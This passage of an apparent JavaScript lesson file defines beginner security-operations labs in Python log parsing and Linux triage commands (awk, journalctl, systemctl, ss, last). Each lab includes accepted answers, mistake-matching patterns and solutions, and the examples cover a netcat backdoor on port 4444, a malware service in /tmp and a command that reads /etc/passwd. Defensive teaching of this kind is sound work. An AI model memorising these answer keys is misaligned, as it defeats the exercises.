/* Study Coach: weeks 5 to 8 for Python, Linux, Terraform, Docker and Kubernetes (40 labs). Adds to window.COACH. */
(function () {
if (!window.COACH) return;
const N = (id, x, y, l, c = 'p') => ({ id, t: 'node', x, y, l, c });
const B = (id, x, y, n, l, c = 'p') => ({ id, t: 'box', x, y, n, l, c });
const C = (id, x, y, l, c = 'p') => ({ id, t: 'chip', x, y, l, c });
const T = (id, x, y, l) => ({ id, t: 'txt', x, y, l, c: 'm' });
const F1 = 'Dec  8 03:14:07 web01 sshd[2211]: Failed password for root from 185.220.101.4 port 52144 ssh2';
const F2 = 'Dec  8 03:14:09 web01 sshd[2213]: Failed password for admin from 185.220.101.4 port 52150 ssh2';

const L = [
/* ============================ PYTHON 9-16 ============================ */
{ id: 'py9', topic: 'py', week: 5, title: 'Reading files: with open', min: 13,
  analogy: 'with open() borrows a book from the library and promises to return it, even if you get interrupted halfway through.',
  learn: [
    '`open("auth.log")` opens a file. Wrapping it in `with ... as f:` gives it the name `f` and closes it automatically when the indented block ends. That\'s a [[context manager|A with block that sets something up and always cleans it up afterwards, even if an error happens.]].',
    'A file works like a list of lines: `for line in f:` walks it one line at a time, so even a huge log never has to fit in memory. Each line ends with a newline; `line.strip()` trims it.'
  ],
  steps: ['`with open("auth.log") as f:`', 'Indent, loop: `for line in f:`', 'Indent again: `print(line.strip())`'],
  viz: { file: 'read.py', lang: 'py', code: ['with open("auth.log") as f:', '    for line in f:', '        print(line.strip())'], steps: [
    { ln: 0, cap: 'open the file and call it f', add: [B('f', 16, 50, 'f', 'auth.log', 'm')] },
    { ln: 1, cap: 'Each pass of the loop gets the next line', add: [C('l1', 50, 30, 'line 1', 'b'), C('l2', 50, 50, 'line 2', 'b'), C('l3', 50, 70, 'line 3', 'b')], e: [['f', 'l1'], ['f', 'l2'], ['f', 'l3']] },
    { ln: 2, cap: 'strip() trims the newline, then print', add: [B('o', 86, 50, 'screen', 'clean lines', 'g')], e: [['f', 'l1'], ['f', 'l2'], ['f', 'l3'], ['l2', 'o']] },
    { ln: -1, cap: 'Block ends: the file closes itself', set: { f: { l: 'closed', c: 'g' } } }
  ] },
  task: { mode: 'py', file: 'read.py', rows: 3, prompt: 'Open **"auth.log"** as **f** and print every **line**, stripped. (3 lines)',
    accept: ['with open("auth.log") as f:\n    for line in f:\n        print(line.strip())', 'with open("auth.log", "r") as f:\n    for line in f:\n        print(line.strip())'],
    acceptRe: [/^with open\("auth\.log"(?:,"r")?\) as f:\n {4}for ([A-Za-z_]\w*) in f:\n {8}print\(\1\.strip\(\)\)$/],
    mistakes: [
      [/open\s*\(\s*auth/, 'The file name is text, so put it in quotes: open("auth.log")'],
      [/^\s*with[^\n:]*\n/m, 'The with line needs a colon at the end.'],
      [/\nfor /, 'Indent the for 4 spaces so it runs while the file is open.'],
      [/strip\s*[^(]/, 'strip is a method: call it with parentheses, line.strip()']
    ],
    hints: ['Line 1: with open("auth.log") as f:', 'Then for line in f: and an indented print(line.strip())'],
    sol: 'with open("auth.log") as f:\n    for line in f:\n        print(line.strip())', out: F1 + '\n' + F2 + '\n...' },
  check: [
    { q: 'What does the with block do when it ends?', o: ['Deletes the file', 'Closes the file automatically', 'Prints the file'], a: 1, why: 'with is a context manager: it always closes the file when the block finishes, even after an error.' }
  ],
  soc: 'Every log-parsing script you write starts with these three lines.', wsl: 'In WSL: sudo cp /var/log/auth.log ~/auth.log, then run your script with python3 read.py.' },

{ id: 'py10', topic: 'py', week: 5, title: 'Filtering with in', min: 12,
  analogy: '"in" is Ctrl+F for Python: is this word anywhere inside that text?',
  learn: [
    '`"Failed" in line` is True when the text "Failed" appears anywhere inside `line`. It\'s the Python version of grep.',
    'Put it in an `if` and only the matching lines get through. Remember the shape: the thing you\'re looking **for** goes first, the thing you\'re looking **in** goes after `in`.'
  ],
  steps: ['`if "Failed password" in line:`', 'Indent: `print(line)`'],
  viz: { file: 'filter.py', lang: 'py', code: ['if "Failed password" in line:', '    print(line)'], steps: [
    { ln: 0, cap: 'Is the phrase inside this line?', add: [C('p', 20, 30, '"Failed password"', 'a'), B('l', 20, 66, 'line', '...Failed password for root...', 'm')] },
    { ln: 0, cap: 'Found it: the condition is True', add: [C('t', 60, 50, 'True', 'g')], e: [['p', 't'], ['l', 't']] },
    { ln: 1, cap: 'So the line is printed', add: [C('o', 88, 50, 'printed', 'g')], e: [['p', 't'], ['l', 't'], ['t', 'o']] }
  ] },
  task: { mode: 'py', file: 'filter.py', rows: 2, prompt: 'Print **line** only if it contains **"Failed password"**. (2 lines)', given: 'line = "' + F1 + '"',
    accept: ['if "Failed password" in line:\n    print(line)'],
    mistakes: [
      [/if\s+line\s+in\s+["']/, 'Flip it: the text you look FOR goes first. if "Failed password" in line:'],
      [/==/, '== checks if the whole line equals the phrase exactly. Use in to look inside it.'],
      [/^\s*if[^\n:]*\n/m, 'End the if line with a colon (:).'],
      [/\nprint/, 'Indent print 4 spaces so it belongs to the if.']
    ],
    hints: ['if "..." in line:', 'Line 2, indented: print(line)'],
    sol: 'if "Failed password" in line:\n    print(line)', out: F1 },
  check: [
    { q: 'What is "root" in "Failed password for root"?', o: ['True', 'False', 'An error'], a: 0, why: '"root" appears inside the text, so in gives True.' }
  ],
  soc: 'in-filters are how your scripts ignore noise and keep only the events that matter.' },

{ id: 'py11', topic: 'py', week: 6, title: 'Regex: find IP addresses', min: 15,
  analogy: 'A regex is a stencil: hold it over messy text and anything that fits the shape pops out.',
  learn: [
    'A [[regular expression|A pattern language for matching text. \\d means any digit, + means one or more, and \\. means a literal dot.]] (regex) describes the shape of text. An IPv4 address has the shape "digits dot digits dot digits dot digits": `\\d+\\.\\d+\\.\\d+\\.\\d+`.',
    '`import re`, then `re.findall(pattern, line)` returns a list of every match. Put an `r` before the quotes (a [[raw string|A string written r"..." so Python leaves backslashes alone and passes them to the regex as-is.]]) so Python leaves the backslashes alone.'
  ],
  steps: ['`import re` (done for you)', 'Pattern: `r"\\d+\\.\\d+\\.\\d+\\.\\d+"`', '`ips = re.findall(pattern, line)`'],
  viz: { file: 'ips.py', lang: 'py', code: ['import re', 'ips = re.findall(r"\\d+\\.\\d+\\.\\d+\\.\\d+", line)'], steps: [
    { ln: 1, cap: '\\d+ means one or more digits', add: [C('d', 20, 30, '\\d+  = 185', 'a')] },
    { ln: 1, cap: '\\. means a real dot (a plain . means "any character")', add: [C('dot', 20, 60, '\\.  = .', 'b')] },
    { ln: 1, cap: 'findall slides the stencil across the whole line', add: [B('l', 58, 44, 'line', '...from 185.220.101.4 port...', 'm')], e: [['d', 'l'], ['dot', 'l']] },
    { ln: 1, cap: 'Every match comes back in a list', add: [C('o', 88, 76, "['185.220.101.4']", 'g')], e: [['d', 'l'], ['dot', 'l'], ['l', 'o']] }
  ] },
  task: { mode: 'py', file: 'ips.py', prompt: 'Store every IPv4 address in **line** into **ips** using **re.findall** and the pattern **\\d+\\.\\d+\\.\\d+\\.\\d+** (as a raw string).', given: 'import re\nline = "' + F1 + '"',
    accept: ['ips = re.findall(r"\\d+\\.\\d+\\.\\d+\\.\\d+", line)', 'ips = re.findall("\\d+\\.\\d+\\.\\d+\\.\\d+", line)', 'ips = re.findall(r"\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}\\.\\d{1,3}", line)'],
    mistakes: [
      [/findall\s*\(\s*line/, 'Pattern first, then the text: re.findall(pattern, line)'],
      [/\\d\+\.\\d/, 'A plain dot means "any character". Escape it as \\. to match a real dot.'],
      [/\bfind_all|findAll/, 'The function is re.findall, all lowercase, no underscore.'],
      [/^\s*findall/, 'findall lives in the re module: re.findall(...)']
    ],
    hints: ['ips = re.findall(PATTERN, line)', 'PATTERN is r"\\d+\\.\\d+\\.\\d+\\.\\d+"'],
    sol: 'ips = re.findall(r"\\d+\\.\\d+\\.\\d+\\.\\d+", line)', out: ">>> ips\n['185.220.101.4']" },
  check: [
    { q: 'In a regex, what does \\d+ match?', o: ['The letter d', 'One or more digits', 'Exactly one dot'], a: 1, why: '\\d is any digit and + means one or more, so \\d+ matches numbers like 185.' }
  ],
  soc: 'Regex pulls IPs, hashes, emails and URLs out of messy logs and phishing emails. Analysts use it in Python, Splunk (rex) and CyberChef.' },

{ id: 'py12', topic: 'py', week: 6, title: 'Counter: instant top talkers', min: 13,
  analogy: 'Counter is a clicker counter for every item at once: hand it a crowd and it tells you how many of each.',
  learn: [
    'In week 3 you counted by hand with a dictionary. `from collections import Counter` does it in one step: `Counter(ips)` counts every value in the list.',
    '`.most_common(3)` returns the top three as pairs of (item, count), biggest first. It\'s Python\'s version of `sort | uniq -c | sort -rn | head -3`.'
  ],
  steps: ['`Counter(ips)` builds the tally', '`.most_common(3)` keeps the top 3', 'Wrap it in `print(...)`'],
  viz: { file: 'top.py', lang: 'py', code: ['from collections import Counter', 'print(Counter(ips).most_common(3))'], steps: [
    { ln: 1, cap: 'A list with repeats', add: [C('a', 14, 24, '185.220.101.4', 'r'), C('b', 14, 44, '185.220.101.4', 'r'), C('c', 14, 64, '10.0.0.9', 'b'), C('d', 14, 84, '45.83.64.12', 'a')] },
    { ln: 1, cap: 'Counter tallies each value', add: [B('k', 52, 54, 'Counter', 'tally', 'p')], e: [['a', 'k'], ['b', 'k'], ['c', 'k'], ['d', 'k']] },
    { ln: 1, cap: 'most_common sorts biggest first', add: [B('o', 86, 54, 'top', '185.220.101.4: 2', 'g')], e: [['a', 'k'], ['b', 'k'], ['c', 'k'], ['d', 'k'], ['k', 'o']] }
  ] },
  task: { mode: 'py', file: 'top.py', prompt: 'Print the **3 most common** items in the list **ips** using **Counter** and **most_common**.', given: 'from collections import Counter\nips = ["185.220.101.4", "185.220.101.4", "10.0.0.9", "45.83.64.12", "185.220.101.4"]',
    accept: ['print(Counter(ips).most_common(3))'],
    mistakes: [
      [/counter\s*\(/, 'Counter starts with a capital C.'],
      [/most_common\s*\(\s*\)/, 'Pass how many you want: most_common(3)'],
      [/mostcommon|most_Common|mostCommon/, 'The method is most_common, with an underscore.']
    ],
    hints: ['Counter(ips) first, then .most_common(...)', 'print(Counter(ips).most_common(_))'],
    sol: 'print(Counter(ips).most_common(3))', out: "[('185.220.101.4', 3), ('10.0.0.9', 1), ('45.83.64.12', 1)]" },
  check: [
    { q: 'What does Counter(["a", "b", "a"]) give for "a"?', o: ['1', '2', '3'], a: 1, why: '"a" appears twice in the list, so its count is 2.' }
  ],
  soc: 'Counter turns a list of IPs, users or domains into a ranked list in one line, perfect for triage reports.' },

{ id: 'py13', topic: 'py', week: 7, title: 'JSON logs', min: 14,
  analogy: 'JSON is a labeled filing box: instead of guessing which column is which, every value comes with its name on it.',
  learn: [
    'Modern tools (cloud logs, EDR, Sentinel exports) write logs as [[JSON|JavaScript Object Notation: text made of "key": value pairs inside curly braces. Python turns it into a dictionary.]]: `{"user": "root", "src_ip": "185.220.101.4"}`.',
    '`import json`, then `event = json.loads(line)` turns the text into a dictionary. Read a field by name: `event["src_ip"]`. No more counting columns like with split().'
  ],
  steps: ['Parse: `event = json.loads(line)`', 'Read a field: `print(event["src_ip"])`'],
  viz: { file: 'parse.py', lang: 'py', code: ['event = json.loads(line)', 'print(event["src_ip"])'], steps: [
    { ln: 0, cap: 'The raw line is just text', add: [B('t', 18, 50, 'text', '{"user": "root", ...}', 'm')] },
    { ln: 0, cap: 'json.loads turns it into a dictionary', add: [B('d', 52, 30, 'user', 'root', 'b'), B('d2', 52, 70, 'src_ip', '185.220.101.4', 'a')], e: [['t', 'd'], ['t', 'd2']] },
    { ln: 1, cap: 'Read any field by its name', add: [C('o', 88, 70, '185.220.101.4', 'g')], e: [['t', 'd'], ['t', 'd2'], ['d2', 'o']] }
  ] },
  task: { mode: 'py', file: 'parse.py', rows: 2, prompt: 'Parse **line** with **json.loads** into **event**, then print its **"src_ip"** field. (2 lines)', given: 'import json\nline = \'{"user": "root", "src_ip": "185.220.101.4", "action": "login_failed"}\'',
    accept: ['event = json.loads(line)\nprint(event["src_ip"])', 'event = json.loads(line)\nprint(event.get("src_ip"))'],
    mistakes: [
      [/json\.load\s*\(/, 'json.load reads from a file. For a string, use json.loads (the s is for string).'],
      [/event\[\s*src_ip\s*\]/, 'The key is text, so quote it: event["src_ip"]'],
      [/event\.src_ip/, 'Dictionaries use square brackets: event["src_ip"]']
    ],
    hints: ['Line 1: event = json.loads(line)', 'Line 2: print(event["______"])'],
    sol: 'event = json.loads(line)\nprint(event["src_ip"])', out: '185.220.101.4' },
  check: [
    { q: 'Why is JSON easier to parse than a space-separated log?', o: ['Each value is labeled with its field name', 'JSON lines are shorter', 'JSON has no quotes'], a: 0, why: 'You read fields by name, so a new column or an extra space never breaks your script.' }
  ],
  soc: 'Cloud and EDR exports are JSON. json.loads is how you script against them.' },

{ id: 'py14', topic: 'py', week: 7, title: 'try and except: survive bad data', min: 13,
  analogy: 'try/except is a safety net under the trapeze: if one move fails, you land softly and the show goes on.',
  learn: [
    'Real logs have junk: a truncated line, a port that says "N/A". Without protection, one bad line crashes the whole script. Wrap the risky part in `try:` and handle the failure in `except`.',
    'Name the error you expect: `int("N/A")` raises a [[ValueError|The error Python raises when a value has the right type but the wrong content, like turning "N/A" into a number.]]. `except ValueError:` catches only that, so real bugs still show up.'
  ],
  steps: ['`try:`', 'Indent the risky line: `n = int(port)`', '`except ValueError:`', 'Indent the fallback: `print("bad port")`'],
  viz: { file: 'safe.py', lang: 'py', code: ['try:', '    n = int(port)', 'except ValueError:', '    print("bad port")'], steps: [
    { ln: [0, 1], cap: 'Try the risky conversion', add: [C('in', 16, 50, '"N/A"', 'r'), B('t', 50, 30, 'try', 'int(port)', 'p')], e: [['in', 't']] },
    { ln: 1, cap: '"N/A" is not a number: ValueError', add: [C('err', 50, 54, 'ValueError', 'r')], e: [['in', 't'], ['t', 'err']] },
    { ln: [2, 3], cap: 'except catches it: no crash, script continues', add: [B('x', 86, 54, 'except', 'bad port', 'g')], e: [['in', 't'], ['t', 'err'], ['err', 'x']] }
  ] },
  task: { mode: 'py', file: 'safe.py', rows: 4, prompt: 'Try **n = int(port)**. If it raises **ValueError**, print **"bad port"**. (4 lines)', given: 'port = "N/A"',
    accept: ['try:\n    n = int(port)\nexcept ValueError:\n    print("bad port")'],
    mistakes: [
      [/catch/, 'Python uses except, not catch.'],
      [/except\s*:/, 'That catches every error, even real bugs. Name the one you expect: except ValueError:'],
      [/^\s*try\s*\n/m, 'try needs a colon: try:'],
      [/valueerror|Valueerror/, 'Error names are capitalized: ValueError']
    ],
    hints: ['try: / indented line / except ValueError: / indented line', 'Line 3 is: except ValueError:'],
    sol: 'try:\n    n = int(port)\nexcept ValueError:\n    print("bad port")', out: 'bad port' },
  check: [
    { q: 'Why catch ValueError instead of every error with a bare except?', o: ['It runs faster', 'So real bugs still show up instead of being hidden', 'Bare except is not allowed'], a: 1, why: 'A bare except hides everything, including typos in your own code. Catch only what you expect.' }
  ],
  soc: 'Scripts that survive messy logs are scripts your team can trust at 3 a.m.' },

{ id: 'py15', topic: 'py', week: 8, title: 'Writing a CSV report', min: 13,
  analogy: 'A CSV is a spreadsheet in plain text: each row is a line and commas are the column walls.',
  learn: [
    '[[CSV|Comma-Separated Values: a plain text table that Excel, Google Sheets and SIEMs can all open.]] is the easiest way to hand results to your lead. Python\'s `csv` module writes it safely, even when values contain commas.',
    'Create a writer with `writer = csv.writer(f)`, then `writer.writerow([...])` writes one row from a list. Start with the header row naming the columns.'
  ],
  steps: ['The file and writer are ready', 'Write the header: `writer.writerow(["ip", "count"])`', 'Later rows follow the same shape'],
  viz: { file: 'report.py', lang: 'py', code: ['with open("report.csv", "w") as f:', '    writer = csv.writer(f)', '    writer.writerow(["ip", "count"])', '    writer.writerow(["185.220.101.4", 211])'], steps: [
    { ln: [0, 1], cap: 'Open report.csv for writing and make a writer', add: [B('w', 18, 50, 'writer', 'report.csv', 'p')] },
    { ln: 2, cap: 'Header row: the column names', add: [C('h', 60, 30, 'ip,count', 'a')], e: [['w', 'h']] },
    { ln: 3, cap: 'Data rows underneath', add: [C('r', 60, 60, '185.220.101.4,211', 'b')], e: [['w', 'h'], ['w', 'r']] },
    { ln: -1, cap: 'Opens straight in Excel', add: [T('n', 60, 86, 'attach it to the ticket')] }
  ] },
  task: { mode: 'py', file: 'report.py', prompt: 'Write the header row **ip, count** using **writer.writerow** and a list of the two column names.', given: 'import csv\nf = open("report.csv", "w")\nwriter = csv.writer(f)',
    accept: ['writer.writerow(["ip", "count"])'],
    mistakes: [
      [/writerow\s*\(\s*["']ip\s*,\s*count["']\s*\)/, 'Pass a list of separate values: ["ip", "count"]. csv adds the commas for you.'],
      [/write_row|writeRow/, 'The method is writerow, all one word.'],
      [/f\.write/, 'That writes raw text. Use the csv writer: writer.writerow([...])']
    ],
    hints: ['writer.writerow( a list )', 'writer.writerow(["ip", "_____"])'],
    sol: 'writer.writerow(["ip", "count"])', out: '$ cat report.csv\nip,count' },
  check: [
    { q: 'Why use the csv module instead of joining strings with commas?', o: ['It handles values that contain commas or quotes safely', 'It is the only way to make files', 'It compresses the file'], a: 0, why: 'A value like "Smith, John" would break a hand-made CSV. The csv module quotes it correctly.' }
  ],
  soc: 'A CSV of IPs and counts is a common deliverable: for block lists, management reports and ticket attachments.' },

{ id: 'py16', topic: 'py', week: 8, title: 'Project: failed-login counter', min: 15,
  analogy: 'You\'re the person at the door with a clipboard: every time someone fails, find their name and add a tally mark.',
  learn: [
    'Put weeks 1 to 8 together. Inside a loop over log lines: if the line has "Failed password", pull out the IP, and add one to that IP\'s count in a dictionary.',
    '`counts.get(ip, 0)` returns the current count, or 0 if the IP is new, so `counts[ip] = counts.get(ip, 0) + 1` works for first-timers too. The IP is 4th from the end: `line.split()[-4]`.'
  ],
  steps: ['`if "Failed password" in line:`', 'Indented: `ip = line.split()[-4]`', 'Indented: `counts[ip] = counts.get(ip, 0) + 1`'],
  viz: { file: 'report.py', lang: 'py', code: ['for line in lines:', '    if "Failed password" in line:', '        ip = line.split()[-4]', '        counts[ip] = counts.get(ip, 0) + 1'], steps: [
    { ln: [0, 1], cap: 'Only failed-login lines get through', add: [B('l', 16, 50, 'line', '...from 185.220.101.4 port 52144 ssh2', 'm')] },
    { ln: 2, cap: 'Counting from the end: [-4] is the IP', add: [C('ip', 50, 26, '185.220.101.4', 'r')], e: [['l', 'ip']] },
    { ln: 3, cap: 'get(ip, 0): current tally, or 0 if new', add: [B('d', 50, 70, 'counts', '185.220.101.4: 1', 'p')], e: [['l', 'ip'], ['ip', 'd']] },
    { ln: 3, cap: 'Each new failure adds one', set: { d: { l: '185.220.101.4: 2', c: 'g' } } }
  ] },
  task: { mode: 'py', file: 'report.py', rows: 3, prompt: 'Inside the loop: if **line** has **"Failed password"**, set **ip = line.split()[-4]** and add one to **counts[ip]** using **counts.get(ip, 0)**. (3 lines)', given: 'counts = {}\nfor line in lines:\n    # your 3 lines go here (write them without the loop\'s indent)',
    accept: ['if "Failed password" in line:\n    ip = line.split()[-4]\n    counts[ip] = counts.get(ip, 0) + 1', 'if "Failed password" in line:\n    ip = line.split()[-4]\n    counts[ip] = 1 + counts.get(ip, 0)'],
    mistakes: [
      [/counts\[ip\]\s*\+=\s*1/, 'For a new IP, counts[ip] doesn\'t exist yet, so += crashes with KeyError. Use counts.get(ip, 0) + 1.'],
      [/get\s*\(\s*ip\s*\)\s*\+/, 'Give get a default: counts.get(ip, 0). Otherwise a new IP returns None and None + 1 fails.'],
      [/split\(\)\[4\]|split\(\)\[-3\]/, 'Count from the end: the IP is the 4th word from the end, [-4].']
    ],
    hints: ['Same if as the boss lab, then two indented lines.', 'Line 3: counts[ip] = counts.get(ip, 0) + 1'],
    sol: 'if "Failed password" in line:\n    ip = line.split()[-4]\n    counts[ip] = counts.get(ip, 0) + 1', out: ">>> counts\n{'185.220.101.4': 211, '45.83.64.12': 88, '10.0.0.9': 1}" },
  check: [
    { q: 'What does counts.get("8.8.8.8", 0) return if that IP is not in counts?', o: ['An error', '0', 'None'], a: 1, why: 'The second argument is the default, returned when the key is missing.' }
  ],
  soc: 'This is the heart of a real failed-login report script. Add Counter and csv from earlier weeks and you have a tool your team can use.' },

/* ============================ LINUX 9-16 ============================ */
{ id: 'lx9', topic: 'lx', week: 5, title: 'awk: grab one column', min: 13,
  analogy: 'awk is a cheese slicer for text: it cuts each line into columns and lets you keep just the slice you want.',
  learn: [
    '[[awk|A Linux tool that splits each line into fields ($1, $2, ...) and lets you print or test them.]] splits every line on spaces. `$1` is the first column, `$2` the second, and so on.',
    'Web access logs start with the client IP, so `awk \'{print $1}\' access.log` prints only the IPs. Single quotes around the program stop the shell from touching the `$`.'
  ],
  steps: ['`awk`', 'The program in single quotes: `\'{print $1}\'`', 'The file: `access.log`'],
  viz: { file: 'shell', lang: 'sh', code: ['awk \'{print $1}\' access.log'], steps: [
    { ln: 0, cap: 'One log line, split into columns', add: [C('c1', 14, 40, '$1 185.220.101.4', 'a'), C('c2', 44, 40, '$2 -', 'm'), C('c3', 66, 40, '$6 "GET', 'm'), C('c4', 88, 40, '$9 404', 'm')] },
    { ln: 0, cap: '{print $1} keeps only the first slice', add: [B('o', 30, 78, 'output', '185.220.101.4', 'g')], e: [['c1', 'o']] },
    { ln: 0, cap: 'Pipe into sort | uniq -c next for the top IPs', add: [T('n', 72, 78, '| sort | uniq -c')] }
  ] },
  task: { mode: 'sh', prompt: 'Print only the **first column** of **access.log** using awk.',
    accept: ['awk \'{print $1}\' access.log', 'awk \'{ print $1 }\' access.log', 'cat access.log | awk \'{print $1}\''],
    mistakes: [
      [/awk\s+"\{print \$1\}"/, 'Use single quotes: in double quotes the shell replaces $1 before awk sees it.'],
      [/awk\s+\{print/, 'Wrap the awk program in single quotes: \'{print $1}\''],
      [/print\s+1\b/, 'Columns use a dollar sign: $1'],
      [/\$0/, '$0 is the whole line. The first column is $1.']
    ],
    hints: ['awk \'{print $_}\' access.log', 'The first column is $1.'],
    sol: 'awk \'{print $1}\' access.log', out: '185.220.101.4\n10.0.0.9\n185.220.101.4\n45.83.64.12' },
  check: [
    { q: 'In awk, what is $3?', o: ['The third column of the line', 'Three dollars', 'The third line of the file'], a: 0, why: 'awk numbers columns from $1. $3 is the third space-separated field.' }
  ],
  soc: 'awk plus sort | uniq -c answers "which IP hit us most?" on any server, no SIEM needed.', wsl: 'In WSL: awk \'{print $1}\' /etc/passwd shows nothing useful; try awk -F: \'{print $1}\' /etc/passwd to list usernames.' },

{ id: 'lx10', topic: 'lx', week: 5, title: 'journalctl: the system diary', min: 12,
  analogy: 'journalctl is the building\'s central diary. Instead of checking each room\'s notebook, you ask the front desk for one room\'s entries.',
  learn: [
    'Modern Linux uses [[systemd|The program that starts and manages services on most Linux systems. It also keeps a central log called the journal.]], which keeps logs in a journal. `journalctl` reads it.',
    '`-u ssh` picks one [[unit|A service that systemd manages, like ssh, nginx or cron.]] (the SSH service) and `--since today` limits the time. Together they show today\'s SSH activity.'
  ],
  steps: ['`journalctl`', 'Pick the service: `-u ssh`', 'Limit the time: `--since today`'],
  viz: { file: 'shell', lang: 'sh', code: ['journalctl -u ssh --since today'], steps: [
    { ln: 0, cap: 'The journal holds every service\'s log', add: [B('j', 16, 50, 'journal', 'all services', 'm')] },
    { ln: 0, cap: '-u ssh: only the SSH service', add: [B('u', 50, 50, 'unit', 'ssh', 'b')], e: [['j', 'u']] },
    { ln: 0, cap: '--since today: only since midnight', add: [B('t', 84, 50, 'since', 'today', 'g')], e: [['j', 'u'], ['u', 't']] }
  ] },
  task: { mode: 'sh', prompt: 'Show journal entries for the **ssh** unit **since today**.',
    accept: ['journalctl -u ssh --since today', 'journalctl --since today -u ssh', 'journalctl -u ssh --since=today', 'journalctl --unit ssh --since today', 'journalctl -u ssh.service --since today'],
    mistakes: [
      [/-u\s+sshd\b/, 'On Ubuntu and Debian the unit is called ssh. (It\'s sshd on some other distros.)'],
      [/--since\s+"?24h/, 'Use the word today here.'],
      [/^journal\s/, 'The command is journalctl.']
    ],
    hints: ['journalctl -u ___ --since today', 'The SSH unit is called ssh.'],
    sol: 'journalctl -u ssh --since today', out: 'Dec 08 03:14:07 web01 sshd[2211]: Failed password for root from 185.220.101.4 port 52144 ssh2\nDec 08 09:02:11 web01 sshd[3101]: Accepted publickey for gaby from 10.0.0.9' },
  check: [
    { q: 'What does -u do in journalctl?', o: ['Shows only one unit (service)', 'Shows only one user', 'Updates the journal'], a: 0, why: '-u filters by systemd unit, like ssh or cron.' }
  ],
  soc: 'Some systems don\'t write auth.log at all; journalctl is where their SSH evidence lives.', wsl: 'WSL may not run systemd by default. Try journalctl --since today; if it says no journal, that\'s expected in WSL.' },

{ id: 'lx11', topic: 'lx', week: 6, title: 'systemctl: services', min: 12,
  analogy: 'systemctl is the building manager\'s control panel: see which machines are on, and switch them on or off.',
  learn: [
    'A [[service|A program that runs in the background, like a web server or SSH. Also called a daemon.]] runs in the background. `systemctl status ssh` shows if SSH is running, since when, and its latest log lines.',
    'Attackers often install their own service so their malware restarts after every reboot. `systemctl list-units --type=service` lists them all, which is a quick way to spot a strange name.'
  ],
  steps: ['`systemctl`', 'Action: `status`', 'Service: `ssh`'],
  viz: { file: 'shell', lang: 'sh', code: ['systemctl status ssh'], steps: [
    { ln: 0, cap: 'systemctl talks to systemd', add: [B('s', 18, 50, 'systemd', 'manager', 'p')] },
    { ln: 0, cap: 'status ssh asks about one service', add: [B('u', 52, 50, 'ssh', 'active (running)', 'g')], e: [['s', 'u']] },
    { ln: 0, cap: 'You also see when it started and recent logs', add: [T('n', 52, 82, 'since Mon 08:00; 3 recent lines')] }
  ] },
  task: { mode: 'sh', prompt: 'Check the **status** of the **ssh** service.',
    accept: ['systemctl status ssh', 'systemctl status ssh.service', 'sudo systemctl status ssh'],
    mistakes: [
      [/systemctl\s+ssh\s+status/, 'Action first, then the service: systemctl status ssh'],
      [/^service\s/, 'service ssh status works on older systems. Use systemctl here.'],
      [/systemctl\s+start/, 'start would turn it on. You only want to look: status.']
    ],
    hints: ['systemctl ACTION SERVICE', 'systemctl status ___'],
    sol: 'systemctl status ssh', out: '● ssh.service - OpenBSD Secure Shell server\n     Active: active (running) since Mon 2026-12-07 08:00:12 UTC\n   Main PID: 812 (sshd)' },
  check: [
    { q: 'You find a service called "updatesvc" running /tmp/.x/run. Why is that suspicious?', o: ['Real services rarely run from /tmp or hidden folders', 'All services are suspicious', 'Its name is too short'], a: 0, why: 'Legit services live in places like /usr/sbin. /tmp and dot-folders are favorite hiding spots for malware.' }
  ],
  soc: 'Checking services is part of every Linux compromise review: attackers love a malicious service for persistence.' },

{ id: 'lx12', topic: 'lx', week: 6, title: 'ss: who\'s listening?', min: 13,
  analogy: 'Every port is a door. ss walks the hallway and lists which doors are open and who\'s waiting behind each one.',
  learn: [
    '`ss` shows network connections. `-t` TCP, `-l` listening only, `-n` show numbers (don\'t look up names), `-p` show the process. Together: `ss -tlnp`.',
    'A [[listening port|A port where a program waits for incoming connections. A backdoor needs one, so an unexpected listener is a red flag.]] you don\'t recognize, like 4444 owned by `nc`, often means a backdoor.'
  ],
  steps: ['`ss`', 'Flags: `-t -l -n -p` (or together `-tlnp`)', 'Look for ports and processes you don\'t expect'],
  viz: { file: 'shell', lang: 'sh', code: ['sudo ss -tlnp'], steps: [
    { ln: 0, cap: 'Port 22: sshd, expected', add: [B('a', 20, 30, ':22', 'sshd', 'g')] },
    { ln: 0, cap: 'Port 80: nginx, expected on a web server', add: [B('b', 50, 30, ':80', 'nginx', 'g')] },
    { ln: 0, cap: 'Port 4444: nc. That\'s a backdoor', add: [B('c', 80, 30, ':4444', 'nc', 'r')] },
    { ln: 0, cap: '-p is why you can see the process name', add: [T('n', 50, 74, '-p needs sudo to show every process')] }
  ] },
  task: { mode: 'sh', prompt: 'List **listening TCP** ports with **numbers** and the **process** behind each (four flags).',
    accept: ['ss -tlnp', 'ss -tulnp', 'ss -ltnp', 'ss -plnt', 'sudo ss -tlnp', 'ss -t -l -n -p'],
    mistakes: [
      [/^netstat/, 'netstat -tlnp does the same on older systems. Use the modern ss here.'],
      [/^ss\s+-tln\s*$/, 'Close! Add p to see which process owns each port.'],
      [/^ss\s+-a\s*$/, '-a shows everything, including thousands of connections. Narrow it with -tlnp.']
    ],
    hints: ['t = TCP, l = listening, n = numbers, p = process', 'ss -____'],
    sol: 'ss -tlnp', out: 'State   Local Address:Port   Process\nLISTEN  0.0.0.0:22           users:(("sshd",pid=812))\nLISTEN  0.0.0.0:80           users:(("nginx",pid=930))\nLISTEN  0.0.0.0:4444         users:(("nc",pid=4242))' },
  check: [
    { q: 'Which listener is most suspicious on a web server?', o: ['nginx on 80', 'sshd on 22', 'nc on 4444'], a: 2, why: 'netcat on a high port is a classic reverse shell or bind shell, not a normal service.' }
  ],
  soc: 'ss -tlnp is one of the first commands in any Linux incident response checklist.' },

{ id: 'lx13', topic: 'lx', week: 7, title: 'last: who logged in', min: 11,
  analogy: 'last is the building\'s sign-in book: every visitor, when they came, where from, and how long they stayed.',
  learn: [
    '`last` reads the login history from `/var/log/wtmp`: user, terminal, source IP and time. `-n 5` shows only the five most recent.',
    'After a brute force alert, `last` answers the scary question: did anyone actually get in? A login for `root` from the attacker\'s IP means the attack worked.'
  ],
  steps: ['`last`', 'Limit to 5: `-n 5`', 'Look for unfamiliar IPs and odd hours'],
  viz: { file: 'shell', lang: 'sh', code: ['last -n 5'], steps: [
    { ln: 0, cap: 'gaby from 10.0.0.9 at 09:02: normal', add: [B('a', 24, 30, 'gaby', '10.0.0.9 09:02', 'g')] },
    { ln: 0, cap: 'root from 185.220.101.4 at 03:20', add: [B('b', 24, 66, 'root', '185.220.101.4 03:20', 'r')] },
